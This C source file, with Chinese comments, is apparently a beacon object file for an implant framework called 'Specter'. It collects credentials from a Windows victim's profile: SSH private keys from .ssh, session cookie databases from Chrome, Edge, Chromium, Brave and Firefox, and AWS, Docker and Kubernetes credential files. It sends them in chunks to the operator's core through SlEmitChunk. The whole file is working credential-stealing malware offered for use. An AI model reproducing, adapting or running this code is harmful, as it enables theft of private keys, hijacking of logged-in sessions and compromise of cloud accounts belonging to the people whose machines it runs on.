/*
 * harvest.c —— 2580 凭据采集 BOF（仅 Windows / Specter 加载）
 *
 * 入口：void go(char *args, int len)；Harvest 无参数，args/len 忽略。
 * 出参（与原生 2580 回执一致，小端）：
 *   [count u32 LE]
 *   每条：[kind len u32][kind utf8][path len u32][path utf8][data len u32][data]
 * 空结果也发 1 片（count = 0），否则 core 等不到 total。
 *
 * 输出经 SlEmitChunk 按 32 KiB 切片，种类 2580；core 重组后走原生落库。
 * 刻意不用 CRT：BOF 加载器只解析 ntdll/kernel32/user32，内存一律 GlobalAlloc。
 */

#include <windows.h>
#include <stdint.h>

__declspec(dllimport) int32_t SlEmitChunk(uint32_t kind, uint32_t seq, uint32_t total,
                                          const void *buf, uintptr_t len);
__declspec(dllimport) int32_t SlJobStopRequested(void);

#define HARVEST_CHUNK_KIND 2580u               /* 分片种类 = 命令号 */
#define HARVEST_CHUNK_BYTES (32u * 1024u)      /* 单条回调承载字节数 */
#define HARVEST_INITIAL_BYTES (64u * 1024u)    /* 结果缓冲初始容量 */
#define HARVEST_MAX_BYTES (32u * 1024u * 1024u) /* 结果总量上限 */
#define HARVEST_PER_FILE_MAX (8u * 1024u * 1024u) /* 单文件读取上限：Chrome/Edge 的 Cookies 常到几 MB，原生实现不设限，这里放到 8 MiB 以免丢大库 */
#define HARVEST_PATH_CHARS 1024                /* 路径缓冲字符数，留足长路径余量 */

typedef struct {
    unsigned char *data; /* GlobalAlloc 缓冲 */
    size_t cap;
    size_t used;
    int failed;   /* 分配失败：停止写入，已写内容照发 */
    int overflow; /* 超过总量上限：同上 */
} HarvestBuffer;

/* 保证还能再写 extra 字节；返回 0 表示写不进去。 */
static int ensure_capacity(HarvestBuffer *b, size_t extra)
{
    if (b->failed || b->overflow) {
        return 0;
    }
    /* 先判上限，避免 used + extra 溢出 size_t。 */
    if (extra > HARVEST_MAX_BYTES || b->used > HARVEST_MAX_BYTES - extra) {
        b->overflow = 1;
        return 0;
    }
    size_t need = b->used + extra;
    if (need <= b->cap) {
        return 1;
    }
    size_t cap = b->cap == 0 ? (size_t)HARVEST_INITIAL_BYTES : b->cap;
    while (cap < need) {
        cap *= 2;
    }
    if (cap > (size_t)HARVEST_MAX_BYTES) {
        cap = (size_t)HARVEST_MAX_BYTES;
    }
    /* 不用 GlobalReAlloc：固定块重分配语义各版本不一，新分配 + 手抄更稳。 */
    unsigned char *next = (unsigned char *)GlobalAlloc(GMEM_FIXED, cap);
    if (next == NULL) {
        b->failed = 1;
        return 0;
    }
    for (size_t i = 0; i < b->used; i++) {
        next[i] = b->data[i];
    }
    if (b->data != NULL) {
        GlobalFree(b->data);
    }
    b->data = next;
    b->cap = cap;
    return 1;
}

static void push_bytes(HarvestBuffer *b, const void *src, size_t n)
{
    if (!ensure_capacity(b, n)) {
        return;
    }
    const unsigned char *s = (const unsigned char *)src;
    for (size_t i = 0; i < n; i++) {
        b->data[b->used + i] = s[i];
    }
    b->used += n;
}

static void push_u32_le(HarvestBuffer *b, uint32_t v)
{
    unsigned char raw[4];
    raw[0] = (unsigned char)v;
    raw[1] = (unsigned char)(v >> 8);
    raw[2] = (unsigned char)(v >> 16);
    raw[3] = (unsigned char)(v >> 24);
    push_bytes(b, raw, 4);
}

static int wcopy(wchar_t *dst, size_t cap, const wchar_t *src)
{
    size_t i = 0;
    while (src[i] != 0) {
        if (i + 1 >= cap) {
            return 0;
        }
        dst[i] = src[i];
        i++;
    }
    dst[i] = 0;
    return 1;
}

static int wcat(wchar_t *dst, size_t cap, const wchar_t *src)
{
    size_t i = 0;
    while (dst[i] != 0) {
        i++;
    }
    return wcopy(dst + i, cap - i, src);
}

static int get_env(const wchar_t *name, wchar_t *out, DWORD cap)
{
    DWORD n = GetEnvironmentVariableW(name, out, cap);
    return n > 0 && n < cap;
}

static int bytes_equal(const unsigned char *p, const char *lit, size_t n)
{
    for (size_t i = 0; i < n; i++) {
        if (p[i] != (unsigned char)lit[i]) {
            return 0;
        }
    }
    return 1;
}

static int bytes_contain(const unsigned char *data, size_t len, const char *needle, size_t n)
{
    if (len < n) {
        return 0;
    }
    for (size_t i = 0; i + n <= len; i++) {
        if (bytes_equal(data + i, needle, n)) {
            return 1;
        }
    }
    return 0;
}

/* 与 agent 原生实现同规则：openssh-key-v1 裸私钥，或 PEM 头且不是 PUBLIC KEY。 */
static int is_private_key(const unsigned char *data, size_t len)
{
    if (len >= 14 && bytes_equal(data, "openssh-key-v1", 13) && data[13] == 0) {
        return 1;
    }
    if (len >= 10 && bytes_equal(data, "-----BEGIN", 10)) {
        size_t header_end = len;
        for (size_t i = 0; i < len; i++) {
            if (data[i] == '\n') {
                header_end = i;
                break;
            }
        }
        if (!bytes_contain(data, header_end, "PUBLIC KEY", 10)) {
            return 1;
        }
    }
    return 0;
}

static int is_dot_name(const wchar_t *name)
{
    if (name[0] != L'.') {
        return 0;
    }
    if (name[1] == 0) {
        return 1;
    }
    return name[1] == L'.' && name[2] == 0;
}

/* 读一个文件并追加一条 entry；读完才定长度，失败整条回滚。
 * require_key 非 0 时要求内容像私钥（用于 .ssh 目录）。 */
static void push_file(HarvestBuffer *b, const char *kind, size_t kind_len, const wchar_t *path,
                      int require_key, uint32_t *count)
{
    if (b->failed || b->overflow || SlJobStopRequested() != 0) {
        return;
    }
    HANDLE file = CreateFileW(path, GENERIC_READ,
                              FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, NULL,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        return;
    }
    LARGE_INTEGER size;
    if (!GetFileSizeEx(file, &size) || size.QuadPart <= 0 ||
        (uint64_t)size.QuadPart > (uint64_t)HARVEST_PER_FILE_MAX) {
        CloseHandle(file);
        return;
    }
    size_t file_len = (size_t)size.QuadPart;

    /* 路径统一转 UTF-8；Rust 侧 read_string 按 UTF-8 解。 */
    int wide_len = WideCharToMultiByte(CP_UTF8, 0, path, -1, NULL, 0, NULL, NULL);
    if (wide_len <= 1) {
        CloseHandle(file);
        return;
    }
    size_t path_len = (size_t)wide_len - 1;
    char *path_utf8 = (char *)GlobalAlloc(GMEM_FIXED, (size_t)wide_len);
    if (path_utf8 == NULL) {
        CloseHandle(file);
        b->failed = 1;
        return;
    }
    WideCharToMultiByte(CP_UTF8, 0, path, -1, path_utf8, wide_len, NULL, NULL);

    size_t entry_start = b->used;
    push_u32_le(b, (uint32_t)kind_len);
    push_bytes(b, kind, kind_len);
    push_u32_le(b, (uint32_t)path_len);
    push_bytes(b, path_utf8, path_len);
    GlobalFree(path_utf8);
    if (b->failed || b->overflow) {
        b->used = entry_start;
        CloseHandle(file);
        return;
    }

    push_u32_le(b, (uint32_t)file_len);
    size_t data_start = b->used;
    if (!ensure_capacity(b, file_len)) {
        b->used = entry_start;
        CloseHandle(file);
        return;
    }

    size_t got = 0;
    while (got < file_len) {
        size_t left = file_len - got;
        DWORD want = (DWORD)(left > 0x10000000u ? 0x10000000u : left);
        DWORD read_now = 0;
        if (!ReadFile(file, b->data + data_start + got, want, &read_now, NULL) || read_now == 0) {
            break;
        }
        got += read_now;
    }
    CloseHandle(file);

    if (got != file_len || (require_key && !is_private_key(b->data + data_start, file_len))) {
        b->used = entry_start;
        return;
    }
    b->used = data_start + file_len;
    (*count)++;
}

static void collect_ssh_keys(HarvestBuffer *b, const wchar_t *profile, uint32_t *count)
{
    wchar_t pattern[HARVEST_PATH_CHARS];
    if (!wcopy(pattern, HARVEST_PATH_CHARS, profile) ||
        !wcat(pattern, HARVEST_PATH_CHARS, L"\\.ssh\\*")) {
        return;
    }
    WIN32_FIND_DATAW item;
    HANDLE find = FindFirstFileW(pattern, &item);
    if (find == INVALID_HANDLE_VALUE) {
        return;
    }
    do {
        if ((item.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0 || is_dot_name(item.cFileName)) {
            continue;
        }
        wchar_t path[HARVEST_PATH_CHARS];
        if (!wcopy(path, HARVEST_PATH_CHARS, profile) ||
            !wcat(path, HARVEST_PATH_CHARS, L"\\.ssh\\") ||
            !wcat(path, HARVEST_PATH_CHARS, item.cFileName)) {
            continue;
        }
        push_file(b, "ssh_key", 7, path, 1, count);
    } while (FindNextFileW(find, &item));
    FindClose(find);
}

static void collect_browser_cookies(HarvestBuffer *b, const wchar_t *local, const wchar_t *roaming,
                                    uint32_t *count)
{
    static const wchar_t *const COOKIE_FILES[] = {
        L"\\Google\\Chrome\\User Data\\Default\\Network\\Cookies",
        L"\\Google\\Chrome\\User Data\\Default\\Cookies",
        L"\\Microsoft\\Edge\\User Data\\Default\\Network\\Cookies",
        L"\\Microsoft\\Edge\\User Data\\Default\\Cookies",
        L"\\Chromium\\User Data\\Default\\Network\\Cookies",
        L"\\Chromium\\User Data\\Default\\Cookies",
        L"\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Network\\Cookies",
        L"\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Cookies",
    };
    if (local != NULL) {
        for (size_t i = 0; i < sizeof(COOKIE_FILES) / sizeof(COOKIE_FILES[0]); i++) {
            wchar_t path[HARVEST_PATH_CHARS];
            if (!wcopy(path, HARVEST_PATH_CHARS, local) ||
                !wcat(path, HARVEST_PATH_CHARS, COOKIE_FILES[i])) {
                continue;
            }
            push_file(b, "cookie_db", 9, path, 0, count);
        }
    }
    if (roaming == NULL) {
        return;
    }
    wchar_t pattern[HARVEST_PATH_CHARS];
    if (!wcopy(pattern, HARVEST_PATH_CHARS, roaming) ||
        !wcat(pattern, HARVEST_PATH_CHARS, L"\\Mozilla\\Firefox\\Profiles\\*")) {
        return;
    }
    WIN32_FIND_DATAW item;
    HANDLE find = FindFirstFileW(pattern, &item);
    if (find == INVALID_HANDLE_VALUE) {
        return;
    }
    do {
        if ((item.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) == 0 || is_dot_name(item.cFileName)) {
            continue;
        }
        wchar_t path[HARVEST_PATH_CHARS];
        if (!wcopy(path, HARVEST_PATH_CHARS, roaming) ||
            !wcat(path, HARVEST_PATH_CHARS, L"\\Mozilla\\Firefox\\Profiles\\") ||
            !wcat(path, HARVEST_PATH_CHARS, item.cFileName) ||
            !wcat(path, HARVEST_PATH_CHARS, L"\\cookies.sqlite")) {
            continue;
        }
        push_file(b, "cookie_db", 9, path, 0, count);
    } while (FindNextFileW(find, &item));
    FindClose(find);
}

static void collect_known_credentials(HarvestBuffer *b, const wchar_t *profile, uint32_t *count)
{
    static const wchar_t *const KNOWN_FILES[] = {
        L"\\.aws\\credentials",
        L"\\.docker\\config.json",
        L"\\.kube\\config",
    };
    for (size_t i = 0; i < sizeof(KNOWN_FILES) / sizeof(KNOWN_FILES[0]); i++) {
        wchar_t path[HARVEST_PATH_CHARS];
        if (!wcopy(path, HARVEST_PATH_CHARS, profile) ||
            !wcat(path, HARVEST_PATH_CHARS, KNOWN_FILES[i])) {
            continue;
        }
        push_file(b, "credentials", 11, path, 0, count);
    }
}

static void emit_bytes(const unsigned char *buf, size_t total_len)
{
    size_t chunk = (size_t)HARVEST_CHUNK_BYTES;
    uint32_t total = (uint32_t)((total_len + chunk - 1) / chunk);
    if (total == 0) {
        total = 1; /* 空结果也必须发 1 片，core 才知道请求结束。 */
    }
    for (uint32_t seq = 0; seq < total; seq++) {
        if (SlJobStopRequested() != 0) {
            return;
        }
        size_t offset = (size_t)seq * chunk;
        size_t remain = total_len > offset ? total_len - offset : 0;
        size_t piece = remain > chunk ? chunk : remain;
        if (SlEmitChunk(HARVEST_CHUNK_KIND, seq, total, buf + offset, (uintptr_t)piece) != 0) {
            return;
        }
    }
}

void go(char *args, int len)
{
    (void)args;
    (void)len;

    HarvestBuffer b;
    b.data = NULL;
    b.cap = 0;
    b.used = 0;
    b.failed = 0;
    b.overflow = 0;

    if (!ensure_capacity(&b, 4)) {
        unsigned char empty[4] = {0, 0, 0, 0};
        emit_bytes(empty, 4);
        return;
    }
    push_u32_le(&b, 0); /* 先占 count 位，枚举完回填。 */

    uint32_t count = 0;
    wchar_t profile[HARVEST_PATH_CHARS];
    wchar_t local[HARVEST_PATH_CHARS];
    wchar_t roaming[HARVEST_PATH_CHARS];
    int have_profile = get_env(L"USERPROFILE", profile, HARVEST_PATH_CHARS);
    if (!have_profile) {
        have_profile = get_env(L"HOME", profile, HARVEST_PATH_CHARS);
    }
    int have_local = get_env(L"LOCALAPPDATA", local, HARVEST_PATH_CHARS);
    int have_roaming = get_env(L"APPDATA", roaming, HARVEST_PATH_CHARS);

    /* 顺序与 agent 原生实现一致：SSH → cookie → 云凭据。 */
    if (have_profile) {
        collect_ssh_keys(&b, profile, &count);
    }
    collect_browser_cookies(&b, have_local ? local : NULL, have_roaming ? roaming : NULL, &count);
    if (have_profile) {
        collect_known_credentials(&b, profile, &count);
    }

    b.data[0] = (unsigned char)count;
    b.data[1] = (unsigned char)(count >> 8);
    b.data[2] = (unsigned char)(count >> 16);
    b.data[3] = (unsigned char)(count >> 24);
    emit_bytes(b.data, b.used);
    GlobalFree(b.data);
}